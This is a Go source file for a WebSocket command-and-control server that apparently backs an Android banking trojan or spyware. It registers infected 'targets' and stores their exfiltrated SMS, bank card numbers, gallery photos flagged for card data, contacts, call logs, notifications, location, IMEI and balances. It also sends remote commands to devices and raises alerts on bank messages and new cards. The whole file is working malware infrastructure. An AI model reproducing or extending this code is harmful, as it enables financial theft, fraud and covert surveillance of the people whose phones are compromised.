package main

import (
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"log"
	"net/http"
	"strconv"
	"sync"
	"time"

	"github.com/gorilla/websocket"
)

var upgrader = websocket.Upgrader{
	ReadBufferSize:  1024 * 1024,
	WriteBufferSize: 1024 * 1024,
	CheckOrigin:     func(r *http.Request) bool { return true },
}

type Client struct {
	Hub      *Hub
	Conn     *websocket.Conn
	DeviceID string
	Send     chan []byte
	closed   bool
	mu       sync.Mutex
	targetID uint
}

func (c *Client) closeSend() {
	c.mu.Lock()
	defer c.mu.Unlock()
	if !c.closed {
		c.closed = true
		close(c.Send)
	}
}

func (c *Client) isClosed() bool {
	c.mu.Lock()
	defer c.mu.Unlock()
	return c.closed
}

type Hub struct {
	Clients    map[string]*Client
	Register   chan *Client
	Unregister chan *Client
	Broadcast  chan []byte
	Done       chan struct{}
	mu         sync.Mutex
}

func NewHub() *Hub {
	return &Hub{
		Clients:    make(map[string]*Client),
		Register:   make(chan *Client, 16),
		Unregister: make(chan *Client, 16),
		Broadcast:  make(chan []byte, 256),
		Done:       make(chan struct{}),
	}
}

func (h *Hub) Run() {
	for {
		select {
		case <-h.Done:
			h.mu.Lock()
			for _, c := range h.Clients {
				c.closeSend()
			}
			h.Clients = make(map[string]*Client)
			h.mu.Unlock()
			return

		case client := <-h.Register:
			h.mu.Lock()
			h.Clients[client.DeviceID] = client
			h.mu.Unlock()
			log.Printf("🟢 Device connected: %s", client.DeviceID)
			h.updateTargetStatus(client.DeviceID, StatusOnline)

		case client := <-h.Unregister:
			h.mu.Lock()
			if c, ok := h.Clients[client.DeviceID]; ok {
				c.closeSend()
				delete(h.Clients, client.DeviceID)
			}
			h.mu.Unlock()
			log.Printf("🔴 Device disconnected: %s", client.DeviceID)
			h.updateTargetStatus(client.DeviceID, StatusOffline)

		case message := <-h.Broadcast:
			h.mu.Lock()
			for _, client := range h.Clients {
				if client.isClosed() {
					continue
				}
				select {
				case client.Send <- message:
				default:
					client.closeSend()
					delete(h.Clients, client.DeviceID)
				}
			}
			h.mu.Unlock()
		}
	}
}

func (h *Hub) Shutdown() {
	select {
	case <-h.Done:
	default:
		close(h.Done)
	}
}

func (h *Hub) updateTargetStatus(deviceID, status string) {
	var t Target
	if err := DB.Where("device_id = ?", deviceID).First(&t).Error; err != nil {
		if status == StatusOnline {
			t = Target{
				DeviceID: deviceID,
				Status:   status,
				LastSeen: time.Now().Format("2006-01-02 15:04:05"),
			}
			DB.Create(&t)
		}
	} else {
		DB.Model(&t).Updates(map[string]interface{}{
			"status":    status,
			"last_seen": time.Now().Format("2006-01-02 15:04:05"),
		})
	}
}

func (h *Hub) SendCommand(deviceID, command string) {
	h.mu.Lock()
	defer h.mu.Unlock()
	client, ok := h.Clients[deviceID]
	if !ok || client.isClosed() {
		return
	}
	msg := map[string]interface{}{
		"type":    "command",
		"command": command,
	}
	data, _ := json.Marshal(msg)
	select {
	case client.Send <- data:
	default:
	}
}

func (h *Hub) SendTo(deviceID string, data []byte) {
	h.mu.Lock()
	defer h.mu.Unlock()
	client, ok := h.Clients[deviceID]
	if !ok || client.isClosed() {
		return
	}
	select {
	case client.Send <- data:
	default:
	}
}

func ServeWS(hub *Hub, w http.ResponseWriter, r *http.Request) {
	// چک توکن (اختیاری)
	if Cfg != nil && Cfg.DeviceSecret != "" {
		token := r.URL.Query().Get("token")
		if token != Cfg.DeviceSecret {
			http.Error(w, "unauthorized", 401)
			return
		}
	}

	conn, err := upgrader.Upgrade(w, r, nil)
	if err != nil {
		log.Println("Upgrade error:", err)
		return
	}

	deviceID := r.URL.Query().Get("device_id")
	if deviceID == "" {
		deviceID = "unknown_" + strconv.FormatInt(time.Now().UnixNano(), 36) + "_" + randHex(4)
	}

	client := &Client{
		Hub:      hub,
		Conn:     conn,
		DeviceID: deviceID,
		Send:     make(chan []byte, 256),
	}

	hub.Register <- client
	go client.writePump()
	go client.readPump()
}

func randHex(n int) string {
	b := make([]byte, n)
	rand.Read(b)
	return hex.EncodeToString(b)
}

func (c *Client) readPump() {
	defer func() {
		select {
		case c.Hub.Unregister <- c:
		default:
		}
		c.Conn.Close()
	}()

	c.Conn.SetReadLimit(10 * 1024 * 1024)
	c.Conn.SetReadDeadline(time.Now().Add(180 * time.Second))
	c.Conn.SetPongHandler(func(string) error {
		c.Conn.SetReadDeadline(time.Now().Add(180 * time.Second))
		return nil
	})

	for {
		_, message, err := c.Conn.ReadMessage()
		if err != nil {
			break
		}
		var msg map[string]interface{}
		if err := json.Unmarshal(message, &msg); err != nil {
			continue
		}
		msgType, _ := msg["type"].(string)
		switch msgType {
		case "register":
			c.handleRegister(msg)
		case "heartbeat":
			c.handleHeartbeat(msg)
		case "location":
			c.handleLocation(msg)
		case "message":
			c.handleMessage(msg)
		case "screenshot":
			c.handleScreenshot(msg)
		case "gallery":
			c.handleGallery(msg)
		case "cards":
			c.handleCards(msg)
		case "apps":
			c.handleApps(msg)
		case "notifications":
			c.handleNotifications(msg)
		case "calls":
			c.handleCalls(msg)
		case "contacts":
			c.handleContacts(msg)
		case "command_response":
			c.handleCommandResponse(msg)
		}
	}
}

func (c *Client) writePump() {
	ticker := time.NewTicker(60 * time.Second)
	defer func() {
		ticker.Stop()
		c.Conn.Close()
	}()

	for {
		select {
		case message, ok := <-c.Send:
			c.Conn.SetWriteDeadline(time.Now().Add(10 * time.Second))
			if !ok {
				c.Conn.WriteMessage(websocket.CloseMessage, []byte{})
				return
			}
			if err := c.Conn.WriteMessage(websocket.TextMessage, message); err != nil {
				return
			}
		case <-ticker.C:
			c.Conn.SetWriteDeadline(time.Now().Add(10 * time.Second))
			if err := c.Conn.WriteMessage(websocket.PingMessage, nil); err != nil {
				return
			}
		}
	}
}

func (c *Client) getTargetID() uint {
	if c.targetID != 0 {
		return c.targetID
	}
	var t Target
	DB.Where("device_id = ?", c.DeviceID).First(&t)
	c.targetID = t.ID
	return t.ID
}

func (c *Client) handleRegister(msg map[string]interface{}) {
	updates := map[string]interface{}{}
	setStr := func(key string, v interface{}) {
		if s, ok := v.(string); ok && s != "" {
			updates[key] = s
		}
	}
	setInt := func(key string, v interface{}) {
		if f, ok := v.(float64); ok && f != 0 {
			updates[key] = int(f)
		}
	}
	setInt64 := func(key string, v interface{}) {
		if f, ok := v.(float64); ok && f != 0 {
			updates[key] = int64(f)
		}
	}
	setBool := func(key string, v interface{}) {
		if b, ok := v.(bool); ok {
			updates[key] = b
		}
	}

	setStr("device_name", msg["device_name"])
	setStr("manufacturer", msg["manufacturer"])
	setStr("model", msg["model"])
	setStr("android_version", msg["android_version"])
	setInt("sdk_version", msg["sdk_version"])
	setStr("app_version", msg["app_version"])
	setStr("app_name", msg["app_name"])
	setStr("ip_address", msg["ip_address"])
	setInt("battery_level", msg["battery_level"])
	setBool("is_charging", msg["is_charging"])
	setInt64("storage_total", msg["storage_total"])
	setInt64("storage_free", msg["storage_free"])
	setInt64("ram_total", msg["ram_total"])
	setInt64("ram_free", msg["ram_free"])
	setStr("cpu_arch", msg["cpu_arch"])
	setStr("resolution", msg["resolution"])
	setStr("operator", msg["operator"])
	setStr("imei", msg["imei"])
	setStr("language", msg["language"])
	setStr("timezone", msg["timezone"])
	setBool("is_rooted", msg["is_rooted"])
	setBool("is_emulator", msg["is_emulator"])
	setInt64("total_balance", msg["total_balance"])

	updates["status"] = StatusOnline
	updates["last_seen"] = time.Now().Format("2006-01-02 15:04:05")

	res := DB.Model(&Target{}).Where("device_id = ?", c.DeviceID).Updates(updates)
	if res.RowsAffected == 0 {
		t := Target{DeviceID: c.DeviceID}
		DB.Create(&t)
		DB.Model(&t).Updates(updates)
		var refreshed Target
		DB.Where("device_id = ?", c.DeviceID).First(&refreshed)
		c.targetID = refreshed.ID
	} else {
		var refreshed Target
		DB.Where("device_id = ?", c.DeviceID).First(&refreshed)
		c.targetID = refreshed.ID
	}
}

func (c *Client) handleHeartbeat(msg map[string]interface{}) {
	updates := map[string]interface{}{
		"status":    StatusOnline,
		"last_seen": time.Now().Format("2006-01-02 15:04:05"),
	}
	if f, ok := msg["battery_level"].(float64); ok {
		updates["battery_level"] = int(f)
	}
	if b, ok := msg["is_charging"].(bool); ok {
		updates["is_charging"] = b
	}
	DB.Model(&Target{}).Where("device_id = ?", c.DeviceID).Updates(updates)

	tid := c.getTargetID()
	if f, ok := msg["battery_level"].(float64); ok && int(f) <= 20 && tid > 0 {
		var t Target
		DB.First(&t, tid)
		ruleEngine.OnBatteryLow(tid, t.DeviceName, int(f))
	}
}

func (c *Client) handleLocation(msg map[string]interface{}) {
	lat, _ := msg["latitude"].(float64)
	lng, _ := msg["longitude"].(float64)
	acc, _ := msg["accuracy"].(float64)

	tid := c.getTargetID()
	if tid > 0 {
		RecordLocation(tid, lat, lng, acc)
	}
	DB.Model(&Target{}).Where("device_id = ?", c.DeviceID).Updates(map[string]interface{}{
		"last_seen": time.Now().Format("2006-01-02 15:04:05"),
	})
}

func (c *Client) handleMessage(msg map[string]interface{}) {
	tid := c.getTargetID()
	phone, _ := msg["phone_number"].(string)
	content, _ := msg["content"].(string)
	direction, _ := msg["direction"].(string)
	isBank, _ := msg["is_bank_msg"].(bool)
	ts, _ := msg["timestamp"].(string)
	if ts == "" {
		ts = time.Now().Format("2006-01-02 15:04:05")
	}

	m := Message{
		TargetID:    tid,
		PhoneNumber: phone,
		Content:     content,
		Direction:   direction,
		Timestamp:   ts,
		IsBankMsg:   isBank,
	}
	DB.Create(&m)

	// Alert برای پیامک بانکی
	if isBank && tid > 0 {
		var t Target
		DB.First(&t, tid)
		ruleEngine.OnBankSMS(tid, phone, content)
		_ = t
	}
}

func (c *Client) handleScreenshot(msg map[string]interface{}) {
	tid := c.getTargetID()
	fileData, _ := msg["file_data"].(string)
	fileSize, _ := msg["file_size"].(float64)
	fileName, _ := msg["file_name"].(string)
	if fileName == "" {
		fileName = "screenshot_" + time.Now().Format("20060102_150405") + ".png"
	}

	s := Screenshot{
		TargetID:  tid,
		FileName:  fileName,
		FileData:  fileData,
		FileSize:  int64(fileSize),
		CreatedAt: time.Now(),
	}
	DB.Create(&s)
}

func (c *Client) handleGallery(msg map[string]interface{}) {
	tid := c.getTargetID()
	fileName, _ := msg["file_name"].(string)
	fileData, _ := msg["file_data"].(string)
	mimeType, _ := msg["mime_type"].(string)
	fileSize, _ := msg["file_size"].(float64)
	hasCard, _ := msg["has_card_data"].(bool)
	lat, _ := msg["latitude"].(float64)
	lng, _ := msg["longitude"].(float64)
	width, _ := msg["width"].(float64)
	height, _ := msg["height"].(float64)

	p := GalleryPhoto{
		TargetID:    tid,
		FileName:    fileName,
		FileData:    fileData,
		MimeType:    mimeType,
		FileSize:    int64(fileSize),
		Width:       int(width),
		Height:      int(height),
		HasCardData: hasCard,
		Latitude:    lat,
		Longitude:   lng,
		CreatedAt:   time.Now(),
	}
	DB.Create(&p)
}

func (c *Client) handleCards(msg map[string]interface{}) {
	tid := c.getTargetID()
	cardNum, _ := msg["card_number"].(string)
	bankName, _ := msg["bank_name"].(string)
	holderName, _ := msg["holder_name"].(string)
	source, _ := msg["source"].(string)
	conf, _ := msg["confidence"].(float64)
	if conf == 0 {
		conf = 0.9
	}

	// deduplicate
	var existing BankCard
	if err := DB.Where("target_id = ? AND card_number = ?", tid, cardNum).First(&existing).Error; err == nil {
		DB.Model(&existing).Updates(map[string]interface{}{
			"bank_name":   bankName,
			"holder_name": holderName,
			"confidence":  conf,
		})
	} else {
		card := BankCard{
			TargetID:   tid,
			CardNumber: cardNum,
			BankName:   bankName,
			HolderName: holderName,
			Source:     source,
			Confidence: conf,
			CreatedAt:  time.Now(),
		}
		DB.Create(&card)
	}
	if tid > 0 {
		ruleEngine.OnNewCard(tid, cardNum, bankName)
	}
}

func (c *Client) handleApps(msg map[string]interface{}) {
	tid := c.getTargetID()
	pkgName, _ := msg["package_name"].(string)
	appName, _ := msg["app_name"].(string)
	verName, _ := msg["version_name"].(string)
	verCode, _ := msg["version_code"].(float64)
	isBank, _ := msg["is_bank_app"].(bool)
	isSystem, _ := msg["is_system"].(bool)
	size, _ := msg["size"].(float64)

	var existing AppInfo
	if err := DB.Where("target_id = ? AND package_name = ?", tid, pkgName).First(&existing).Error; err == nil {
		DB.Model(&existing).Updates(map[string]interface{}{
			"app_name":     appName,
			"version_name": verName,
			"version_code": int(verCode),
			"is_bank_app":  isBank,
			"size":         int64(size),
		})
	} else {
		app := AppInfo{
			TargetID:    tid,
			PackageName: pkgName,
			AppName:     appName,
			VersionName: verName,
			VersionCode: int(verCode),
			IsBankApp:   isBank,
			IsSystem:    isSystem,
			Size:        int64(size),
			CreatedAt:   time.Now(),
		}
		DB.Create(&app)
		if isBank && tid > 0 {
			ruleEngine.OnAppInstalled(tid, appName)
		}
	}
}

func (c *Client) handleNotifications(msg map[string]interface{}) {
	tid := c.getTargetID()
	appName, _ := msg["app_name"].(string)
	title, _ := msg["title"].(string)
	text, _ := msg["text"].(string)

	n := Notification{
		TargetID:  tid,
		AppName:   appName,
		Title:     title,
		Text:      text,
		CreatedAt: time.Now(),
	}
	DB.Create(&n)
}

func (c *Client) handleCalls(msg map[string]interface{}) {
	tid := c.getTargetID()
	number, _ := msg["phone_number"].(string)
	callType, _ := msg["type"].(string)
	duration, _ := msg["duration"].(float64)

	call := CallRecord{
		TargetID:    tid,
		PhoneNumber: number,
		Type:        callType,
		Duration:    int(duration),
		CreatedAt:   time.Now(),
	}
	DB.Create(&call)
}

func (c *Client) handleContacts(msg map[string]interface{}) {
	tid := c.getTargetID()
	name, _ := msg["name"].(string)
	phone, _ := msg["phone_number"].(string)
	isFav, _ := msg["is_favorite"].(bool)

	var existing Contact
	if err := DB.Where("target_id = ? AND phone_number = ?", tid, phone).First(&existing).Error; err == nil {
		DB.Model(&existing).Updates(map[string]interface{}{
			"name":        name,
			"is_favorite": isFav,
		})
	} else {
		ct := Contact{
			TargetID:    tid,
			Name:        name,
			PhoneNumber: phone,
			IsFavorite:  isFav,
			CreatedAt:   time.Now(),
		}
		DB.Create(&ct)
	}
}

func (c *Client) handleCommandResponse(msg map[string]interface{}) {
	cmdType, _ := msg["command"].(string)
	status, _ := msg["status"].(string)
	result, _ := msg["result"].(string)

	tid := c.getTargetID()
	var cmd Command
	if err := DB.Where("target_id = ? AND type = ? AND status = ?", tid, cmdType, "pending").
		Order("created_at DESC").First(&cmd).Error; err == nil {
		DB.Model(&cmd).Update("status", status)
	}

	logInfof("Command response from %s: %s = %s", c.DeviceID, cmdType, status)
	if result != "" {
		logDebugf("Result: %s", result)
	}
}
